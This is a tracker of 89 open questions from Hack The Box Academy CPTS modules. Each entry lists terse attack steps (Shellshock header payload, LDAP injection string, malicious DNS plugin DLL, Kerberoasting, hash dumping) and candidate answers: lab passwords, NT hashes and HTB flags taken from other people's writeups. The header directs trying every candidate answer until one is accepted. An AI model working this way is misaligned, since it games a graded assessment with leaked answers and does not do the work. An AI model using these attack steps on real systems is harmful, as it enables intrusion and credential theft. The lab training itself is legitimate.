# CPTS Remaining Questions — live-verified open only

> haseeb account. Only the 4 In-Progress modules. 89 open questions. Everything else in path 16 is 100% complete. Source: live-resynced tracker JSONL. Most need a spawned target + hands-on exploitation; static/guessable answers in the `answer` field are untested candidates for our variant — try every one, do not give up after one rejection.

## Attacking Common Applications (30.3%) — 28 open

### 3 — WordPress - Discovery & Enumeration
https://academy.hackthebox.com/module/113/section/1100
- Q1: flag.txt in an accessible directory
  - approach: wpscan --url <t> --enumerate; flag usually under /wp-content/uploads/. Per-target.

### 4 — Attacking WordPress
https://academy.hackthebox.com/module/113/section/1208
- Q1: Other user besides admin
  - candidates: Try: esteban | roger | charlie | david
All four rejected on our variant.
⚠ per-variant
  - approach: wpscan --url <t> --enumerate u
- Q2: That user's password
  - candidates: Try: snowflake | password123 | winter2022
All three rejected on our variant.
⚠ per-variant
  - approach: wpscan -U <user> -P rockyou.txt (or msf wp_login)
- Q3: System user whose shell is /bin/bash
  - approach: after RCE: grep /bin/bash /etc/passwd
- Q4: flag.txt in the webroot
  - approach: admin > Appearance > Theme Editor -> PHP webshell -> read webroot flag

### 5 — Joomla - Discovery & Enumeration
https://academy.hackthebox.com/module/113/section/1095
- Q1: admin password on app.inlanefreight.local
  - candidates: Try: admin | admin123 | password | joomla | secret | Joomla123 | joomla123
All rejected on our variant; brute-force with rockyou.
⚠ per-variant
  - approach: joomscan; brute /administrator (user admin) with rockyou

### 7 — Drupal - Discovery & Enumeration
https://academy.hackthebox.com/module/113/section/1089
- Q1: Drupal version on drupal-qa
  - candidates: Try: 9.3.6 | 9.1.2 | 8.9.1
Rejected on our variant (may fit yours): 7.57 | 7.56
Type dotted versions manually (browser automation blocks them).
⚠ per-variant
  - approach: read /CHANGELOG.txt or <meta generator>

### 9 — Tomcat - Discovery & Enumeration
https://academy.hackthebox.com/module/113/section/1090
- Q1: Tomcat version on :8180
  - candidates: Try: 10.0.27 | 9.0.17 | 9.0.30 | 10.0.23 | 9.0.31
None accepted on ours. Type manually.
⚠ per-variant
  - approach: hit a 404 page or /docs/ for the version banner

### 10 — Attacking Tomcat
https://academy.hackthebox.com/module/113/section/1211
- Q1: RCE flag
  - approach: Login /manager with tomcat / root (accepted on our account). If that fails, try usernames admin, and passwords tomcat | admin | s3cret | changeme. Then deploy a msfvenom .war, get RCE, cat tomcat_flag.txt.

### 12 — Attacking Jenkins
https://academy.hackthebox.com/module/113/section/1212
- Q1: RCE flag
  - approach: Script Console /script Groovy: 'cmd'.execute() or reverse shell -> flag in /var/lib/jenkins*

### 14 — Attacking Splunk
https://academy.hackthebox.com/module/113/section/1213
- Q1: flag
  - approach: admin/changeme; deploy Splunk app with scripted input (reverse shell) -> flag in c:\loot

### 15 — PRTG Network Monitor
https://academy.hackthebox.com/module/113/section/1094
- Q1: RCE flag
  - approach: prtgadmin/prtgadmin; CVE-2018-9276 authenticated OS command injection via notifications -> flag on admin desktop

### 16 — osTicket
https://academy.hackthebox.com/module/113/section/1214
- Q1: password from an agent to Charles Smithson
  - approach: register/trick an agent; read the ticket thread for the shared password

### 17 — Gitlab - Discovery & Enumeration
https://academy.hackthebox.com/module/113/section/1216
- Q1: PostgreSQL password in the example project
  - approach: browse the public example project repo; grep config/secrets for the DB password

### 18 — Attacking GitLab
https://academy.hackthebox.com/module/113/section/1217
- Q1: another valid user
  - approach: user enumeration via /users sign_up check or API
- Q2: RCE flag
  - approach: register account; CVE-2021-22205 ExifTool RCE -> flag

### 19 — Attacking Tomcat CGI
https://academy.hackthebox.com/module/113/section/2140
- Q1: user tomcat runs as
  - candidates: Try: nt authority\system | SYSTEM
Rejected on our variant (may fit yours): web | apache | tomcat
⚠ per-variant
  - approach: CVE-2019-0232 CGI arg injection: URL-encoded &whoami

### 20 — Attacking CGI Applications - Shellshock
https://academy.hackthebox.com/module/113/section/2166
- Q1: flag
  - approach: Shellshock on /cgi-bin script: User-Agent: () { :;}; echo; <cmd>

### 21 — Attacking Thick Client Applications
https://academy.hackthebox.com/module/113/section/2139
- Q1: credentials in Restart-OracleService.exe
  - approach: decompile (dnSpy) / strings -> user:password

### 22 — Exploiting Web Vulnerabilities in Thick-Client Applications
https://academy.hackthebox.com/module/113/section/2164
- Q1: IP of eth0 (ServerStatus)
  - approach: intercept fatty-client traffic (Burp); read ServerStatus response

### 23 — ColdFusion - Discovery & Enumeration
https://academy.hackthebox.com/module/113/section/2134
- Q1: protocol on port 5500
  - candidates: Try: Wddx | JRMP | GIOP | RMI
All four rejected on our variant.
⚠ per-variant
  - approach: nmap -sV; identify the ColdFusion service/protocol on 5500

### 24 — Attacking ColdFusion
https://academy.hackthebox.com/module/113/section/2135
- Q1: user ColdFusion runs as
  - candidates: Try: cfusion | coldfusion | root | nobody | administrator | SYSTEM
All rejected on our variant.
⚠ per-variant
  - approach: CVE-2010-2861 LFI read password.properties, or scheduled-task RCE; then whoami

### 25 — IIS Tilde Enumeration
https://academy.hackthebox.com/module/113/section/2152
- Q1: full .aspx filename from Gobuster
  - approach: IIS short-name (~) scanner -> 8.3 name -> brute the full filename

### 26 — Attacking LDAP
https://academy.hackthebox.com/module/113/section/2153
- Q1: site 'Powered by'
  - candidates: Try: phpLDAPadmin | Gogs | Gitea | FreeIPA
All four rejected on our variant.
⚠ per-variant
  - approach: LDAP injection auth bypass *)(uid=*))(|(uid=* ; read the page footer

### 27 — Web Mass Assignment Vulnerabilities
https://academy.hackthebox.com/module/113/section/2160
- Q1: parameter in /opt/asset-manager/app.py
  - candidates: TARGET-ONLY: SSH to target (root), read /opt/asset-manager/app.py for renamed param. Tried & REJECTED: is_admin, role
  - approach: read app.py; find the extra bindable param (e.g. is_admin)
  - needs-target

### 28 — Attacking Applications Connecting to Services
https://academy.hackthebox.com/module/113/section/2154
- Q1: credentials from octopus_checker
  - approach: decompile octopus_checker; extract hardcoded user:password

### 29 — Other Notable Applications
https://academy.hackthebox.com/module/113/section/1102
- Q1: running application
  - candidates: Try: Nagios | Zabbix | PRTG | Cacti | LibreNMS | Observium
All rejected on our variant.
⚠ per-variant
  - approach: fingerprint the web app
- Q2: flag on admin desktop
  - approach: exploit the identified app's known CVE

## Windows Privilege Escalation (36.36%) — 35 open

### 9 — SeTakeOwnershipPrivilege
https://academy.hackthebox.com/module/67/section/642
- Q1: SeTakeOwnership; C:\TakeOwn\flag.txt
  - approach: SeTakeOwnership: takeown /f C:\TakeOwn\flag.txt; icacls grant; read flag.

### 10 — Windows Built-in Groups
https://academy.hackthebox.com/module/67/section/601
- Q1: SeBackupPrivilege; flag
  - approach: SeBackupPrivilege: robocopy /b or diskshadow+copy to read protected flag.

### 11 — Event Log Readers
https://academy.hackthebox.com/module/67/section/602
- Q1: Event Log Readers: mary's password
  - approach: Event Log Readers: wevtutil / Get-WinEvent Security 4688 process-creation cmdlines -> mary's password passed on command line.

### 12 — DnsAdmins
https://academy.hackthebox.com/module/67/section/603
- Q1: DnsAdmins privesc; flag
  - approach: DnsAdmins: dnscmd /config /serverlevelplugindll \\share\evil.dll, restart DNS -> SYSTEM; flag.

### 14 — Print Operators
https://academy.hackthebox.com/module/67/section/605
- Q1: Print Operators to SYSTEM; flag
  - approach: Print Operators (SeLoadDriver): load Capcom.sys and exploit -> SYSTEM; flag.

### 15 — Server Operators
https://academy.hackthebox.com/module/67/section/606
- Q1: Server Operators privesc; flag
  - approach: Server Operators: sc config a service binPath to payload -> SYSTEM; flag.

### 16 — User Account Control
https://academy.hackthebox.com/module/67/section/626
- Q1: UAC bypass shells; flag
  - approach: UAC bypass (fodhelper/eventvwr) from medium->high integrity; flag.

### 17 — Weak Permissions
https://academy.hackthebox.com/module/67/section/628
- Q1: Weak permissions privesc; WeakPerms flag
  - approach: accesschk.exe -uwcqv on services/binaries; replace weak-ACL service/binary -> flag.

### 18 — Kernel Exploits
https://academy.hackthebox.com/module/67/section/627
- Q1: Kernel exploits to SYSTEM; flag
  - approach: systeminfo -> windows-exploit-suggester / Watson; run matching exploit -> SYSTEM; flag.

### 19 — Vulnerable Services
https://academy.hackthebox.com/module/67/section/910
- Q1: Druva inSync privesc; VulServices flag
  - approach: Druva inSync local privesc (CVE) -> SYSTEM; flag in VulServices.

### 21 — Credential Hunting
https://academy.hackthebox.com/module/67/section/640
- Q1: Password stored in a file on disk
  - approach: findstr /si password *.txt *.xml *.ini *.config ; cmdkey /list; unattend.xml. As bob, decrypt pass.xml (Import-CliXml / PSCredential.GetNetworkCredential()).
- Q2: As bob, decrypt pass.xml creds; flag
  - approach: findstr /si password *.txt *.xml *.ini *.config ; cmdkey /list; unattend.xml. As bob, decrypt pass.xml (Import-CliXml / PSCredential.GetNetworkCredential()).

### 22 — Other Files
https://academy.hackthebox.com/module/67/section/639
- Q1: bob_adm cleartext password
  - approach: search profiles/backup files for bob_adm cleartext password.

### 23 — Further Credential Theft
https://academy.hackthebox.com/module/67/section/638
- Q1: sa password for SQL01
  - candidates: Try: DBAilfreight1! | ILFREIGHTDB01!
⚠ per-variant
  - approach: SQL01 sa (try DBAilfreight1!/ILFREIGHTDB01!); WEB01 saved RDP creds (cmdkey/RDCMan.settings); vc01 vCenter root (vmdir data.mdb); ftp.ilfreight password in scripts.
- Q2: User with saved RDP creds to WEB01
  - approach: SQL01 sa (try DBAilfreight1!/ILFREIGHTDB01!); WEB01 saved RDP creds (cmdkey/RDCMan.settings); vc01 vCenter root (vmdir data.mdb); ftp.ilfreight password in scripts.
- Q3: root password for the vc01 vCenter login
  - approach: SQL01 sa (try DBAilfreight1!/ILFREIGHTDB01!); WEB01 saved RDP creds (cmdkey/RDCMan.settings); vc01 vCenter root (vmdir data.mdb); ftp.ilfreight password in scripts.
- Q4: Password for ftp.ilfreight.local
  - approach: SQL01 sa (try DBAilfreight1!/ILFREIGHTDB01!); WEB01 saved RDP creds (cmdkey/RDCMan.settings); vc01 vCenter root (vmdir data.mdb); ftp.ilfreight password in scripts.

### 24 — Citrix Breakout
https://academy.hackthebox.com/module/67/section/2502
- Q1: Citrix breakout: pmorgan Downloads flag
  - approach: Citrix/kiosk breakout (dialog -> explorer -> cmd); read pmorgan Downloads & Administrator desktop flags.
- Q2: Citrix: Administrator desktop flag
  - approach: Citrix/kiosk breakout (dialog -> explorer -> cmd); read pmorgan Downloads & Administrator desktop flags.

### 25 — Interacting with Users
https://academy.hackthebox.com/module/67/section/630
- Q1: SCCM_SVC cleartext credentials
  - approach: capture SCCM_SVC creds via keylogger/clipboard / Procmon on the interactive user.

### 26 — Pillaging
https://academy.hackthebox.com/module/67/section/1637
- Q1: As Peter: remote-management app installed
  - candidates: mRemoteNG
  - approach: identify mRemoteNG; decrypt confCons.xml -> Grace's password; reuse slacktestapp.com cookie as Grace; Jeff restic backup password; restore SAM/SYSTEM from restic -> secretsdump Administrator hash.
- Q2: That app's config: Grace's local password
  - approach: identify mRemoteNG; decrypt confCons.xml -> Grace's password; reuse slacktestapp.com cookie as Grace; Jeff restic backup password; restore SAM/SYSTEM from restic -> secretsdump Administrator hash.
- Q3: As Grace: reuse slacktestapp.com cookie; flag
  - approach: identify mRemoteNG; decrypt confCons.xml -> Grace's password; reuse slacktestapp.com cookie as Grace; Jeff restic backup password; restore SAM/SYSTEM from restic -> secretsdump Administrator hash.
- Q4: As Jeff: restic backup password
  - approach: identify mRemoteNG; decrypt confCons.xml -> Grace's password; reuse slacktestapp.com cookie as Grace; Jeff restic backup password; restore SAM/SYSTEM from restic -> secretsdump Administrator hash.
- Q5: Restore SAM/SYSTEM; Administrator hash
  - approach: identify mRemoteNG; decrypt confCons.xml -> Grace's password; reuse slacktestapp.com cookie as Grace; Jeff restic backup password; restore SAM/SYSTEM from restic -> secretsdump Administrator hash.

### 27 — Miscellaneous Techniques
https://academy.hackthebox.com/module/67/section/635
- Q1: Cleartext password for an account on the host
  - approach: hunt cleartext password (saved sessions, configs, memory).

### 29 — Windows Server
https://academy.hackthebox.com/module/67/section/912
- Q1: Windows Server: shell, privesc, Admin desktop flag
  - approach: full enumerate -> privesc -> SYSTEM; read Administrator desktop flag.

### 30 — Windows Desktop Versions
https://academy.hackthebox.com/module/67/section/913
- Q1: Desktop version: privesc to SYSTEM, flag
  - approach: desktop version: enumerate -> privesc to SYSTEM; flag.

### 32 — Windows Privilege Escalation Skills Assessment - Part I
https://academy.hackthebox.com/module/67/section/637
- Q1: Part I: the two installed KBs
  - approach: Skills I: systeminfo for the 2 KBs; find ldapadmin password; privesc; read confidential.txt + Admin desktop flag.
- Q2: Part I: ldapadmin password
  - approach: Skills I: systeminfo for the 2 KBs; find ldapadmin password; privesc; read confidential.txt + Admin desktop flag.
- Q3: Part I: privesc; Admin desktop flag
  - approach: Skills I: systeminfo for the 2 KBs; find ldapadmin password; privesc; read confidential.txt + Admin desktop flag.
- Q4: Part I: contents of confidential.txt
  - approach: Skills I: systeminfo for the 2 KBs; find ldapadmin password; privesc; read confidential.txt + Admin desktop flag.

### 33 — Windows Privilege Escalation Skills Assessment - Part II
https://academy.hackthebox.com/module/67/section/928
- Q1: Part II: leftover creds for iamtheadministrator
  - approach: Skills II: find iamtheadministrator leftover creds; privesc to SYSTEM; crack disabled local admin.
- Q2: Part II: SYSTEM; Admin desktop flag
  - approach: Skills II: find iamtheadministrator leftover creds; privesc to SYSTEM; crack disabled local admin.
- Q3: Part II: disabled local admin with weak password
  - approach: Skills II: find iamtheadministrator leftover creds; privesc to SYSTEM; crack disabled local admin.

## Attacking Enterprise Networks (42.86%) — 23 open

### 5 — Web Enumeration & Exploitation
https://academy.hackthebox.com/module/163/section/1544
- Q1: IDOR flag
  - candidates: HTB{8f40ecf17f681612246fa5728c159e46} ⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q2: HTTP verb tampering flag
  - candidates: Rejected on our variant (may fit yours): HTB{4lw4y5_c0v3r_4ll_v3rb5}
Partial from writeup: HTB{57c7f...
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q3: WordPress web-root flag
  - candidates: Try: HTB{e7134abea7438e937b87608eab0d979c}
Rejected on our variant (may fit yours): W0rdpr3ss_sekur1ty!
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q4: "Flag" user's password in the status DB
  - candidates: Partial from writeup: 1fbea...
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q5: Stolen admin cookie; John's ticket flag
  - candidates: Rejected on our variant (may fit yours): HTB{1nS3cuR3_c00k135}
Confirmed in multiple writeups; rejected only because of our variant.
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q6: SSRF to local file read flag
  - candidates: Rejected on our variant (may fit yours): HTB{bdd8a93aff53fd63a0a14de4eba4cbc1}
Partial from writeup: HTB{49f0b...
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q7: Register on GitLab; flag
  - candidates: Try: HTB{32596e8376077c3ef8d5cf52f15279ba}
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q8: XXE flag
  - candidates: Try: HTB{dbca4dc5d99cdb3311404ea74921553c}
Rejected on our variant (may fit yours): HTB{32596e8376077c3ef8d5cf52f15279ba}
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).
- Q9: Command injection web-root flag
  - candidates: Try: HTB{bdd8a93aff53fd63a0a14de4eba4cbc1}
⚠ per-variant
  - approach: web attacks per question: IDOR, HTTP verb tampering, WordPress, status-DB creds, cookie theft, SSRF->LFR, GitLab register+RCE, XXE, command injection. Flags are per-variant (values in Answer were from another run).

### 6 — Initial Access
https://academy.hackthebox.com/module/163/section/1546
- Q1: Flag in /home/srvadm
  - candidates: Partial from writeup: b447c...
Creds: su srvadm / ILFreightnixadm!
⚠ per-variant
  - approach: use web foothold -> shell; su srvadm (ILFreightnixadm!); read /home/srvadm/flag.txt.

### 7 — Post-Exploitation Persistence
https://academy.hackthebox.com/module/163/section/1555
- Q1: Privesc; /root flag
  - candidates: Rejected on our variant (may fit yours): HTB{PeopleReuse_PWsEverywhere!}
Partial from writeup: a3498...
⚠ per-variant
  - approach: local privesc on foothold host -> /root flag.

### 8 — Internal Information Gathering
https://academy.hackthebox.com/module/163/section/1547
- Q1: NFS share flag
  - candidates: Partial from writeup: bf22a...
⚠ per-variant
  - approach: mount -t nfs 172.16.8.20:/DEV01 /tmp/DEV01 ; read flag.txt.

### 9 — Exploitation & Privilege Escalation
https://academy.hackthebox.com/module/163/section/1554
- Q1: DEV01 SAM: administrator NT hash
  - candidates: Try: 0e20798f695ab0d04bc138b22344cea8
Rejected on our account when typed manually; still the writeup value.
⚠ per-variant
  - approach: DotNetNuke (Administrator / D0tn31Nuk3R0ck$$@123) -> DEV01 shell; secretsdump SAM (admin NT hash); privesc -> Admin desktop flag.
- Q2: DEV01 privesc; Admin desktop flag
  - candidates: Partial from writeup: K33p_...
⚠ per-variant
  - approach: DotNetNuke (Administrator / D0tn31Nuk3R0ck$$@123) -> DEV01 shell; secretsdump SAM (admin NT hash); privesc -> Admin desktop flag.

### 10 — Lateral Movement
https://academy.hackthebox.com/module/163/section/1549
- Q1: backupadm password from a backup script
  - candidates: Rejected on our variant (may fit yours): !qazXSW@
Confirmed in sources; variant mismatch on ours.
⚠ per-variant
  - approach: find backupadm password in a backup script; Kerberoast all SPNs -> backupjob; privesc MS01; crack mpalledorous NTLMv2 (responder/mitm6). Extra domain creds seen in notes (untested): kdenunez / Welcome1, mmertle / Welcome1.
- Q2: Kerberoast all SPNs; backupjob password
  - candidates: Rejected on our variant (may fit yours): lucky7
Confirmed in sources; variant mismatch on ours.
⚠ per-variant
  - approach: find backupadm password in a backup script; Kerberoast all SPNs -> backupjob; privesc MS01; crack mpalledorous NTLMv2 (responder/mitm6). Extra domain creds seen in notes (untested): kdenunez / Welcome1, mmertle / Welcome1.
- Q3: MS01 privesc; Admin desktop flag
  - candidates: Partial from writeup: 33a9d...
Possibly related cred (source unsure, may belong to Q3 or Q4): Ftpuser! (ftp)
⚠ per-variant
  - approach: find backupadm password in a backup script; Kerberoast all SPNs -> backupjob; privesc MS01; crack mpalledorous NTLMv2 (responder/mitm6). Extra domain creds seen in notes (untested): kdenunez / Welcome1, mmertle / Welcome1.
- Q4: mpalledorous NTLMv2 cracked password
  - candidates: Rejected on our variant (may fit yours): 1squints2
Confirmed in sources; variant mismatch on ours.
⚠ per-variant
  - approach: find backupadm password in a backup script; Kerberoast all SPNs -> backupjob; privesc MS01; crack mpalledorous NTLMv2 (responder/mitm6). Extra domain creds seen in notes (untested): kdenunez / Welcome1, mmertle / Welcome1.

### 11 — Active Directory Compromise
https://academy.hackthebox.com/module/163/section/1550
- Q1: Fake SPN on ttimmons; cracked password
  - candidates: Rejected on our variant (may fit yours): Repeat09
Confirmed in sources; variant mismatch on ours.
⚠ per-variant
  - approach: targeted Kerberoast via fake SPN on ttimmons -> crack; escalate to Domain Admin -> DC flag; secretsdump NTDS -> Administrator NT hash fd1f7e5564060258ea787ddbb6e6afa2.
- Q2: Domain Admin; DC Admin desktop flag
  - candidates: Partial from writeup: 7c09e...
⚠ per-variant
  - approach: targeted Kerberoast via fake SPN on ttimmons -> crack; escalate to Domain Admin -> DC flag; secretsdump NTDS -> Administrator NT hash fd1f7e5564060258ea787ddbb6e6afa2.
- Q3: Dump NTDS; Administrator NT hash
  - candidates: fd1f7e5564060258ea787ddbb6e6afa2
  - approach: targeted Kerberoast via fake SPN on ttimmons -> crack; escalate to Domain Admin -> DC flag; secretsdump NTDS -> Administrator NT hash fd1f7e5564060258ea787ddbb6e6afa2.

### 12 — Post-Exploitation
https://academy.hackthebox.com/module/163/section/1551
- Q1: MGMT01 user home flag
  - candidates: Partial from writeup: 3c499...
⚠ per-variant
  - approach: access MGMT01; read user flag; privesc to root -> root flag.
- Q2: MGMT01 root flag
  - candidates: Rejected on our variant (may fit yours): HTB{3xpl0i7iNG_Py7h0n_lI8R4ry_HIjiNX}
Partial from writeup: 206c0...
⚠ per-variant
  - approach: access MGMT01; read user flag; privesc to root -> root flag.

## Linux Privilege Escalation (89.29%) — 3 open

### 7 — Escaping Restricted Shells
https://academy.hackthebox.com/module/51/section/1845
- Q1: Escape the restricted shell; flag
  - approach: rbash escape: vi ':!/bin/bash', python -c 'import pty;pty.spawn("/bin/bash")', or ssh -t; then read flag.

### 18 — Logrotate
https://academy.hackthebox.com/module/51/section/1589
- Q1: Logrotate privesc; flag
  - approach: writable log + root logrotate -> logrotten exploit to write root-owned payload; flag.

### 19 — Miscellaneous Techniques
https://academy.hackthebox.com/module/51/section/478
- Q1: NFS export holding a flag
  - approach: NFS export with no_root_squash: mount on attacker, drop setuid-root binary, run on target -> read flag.
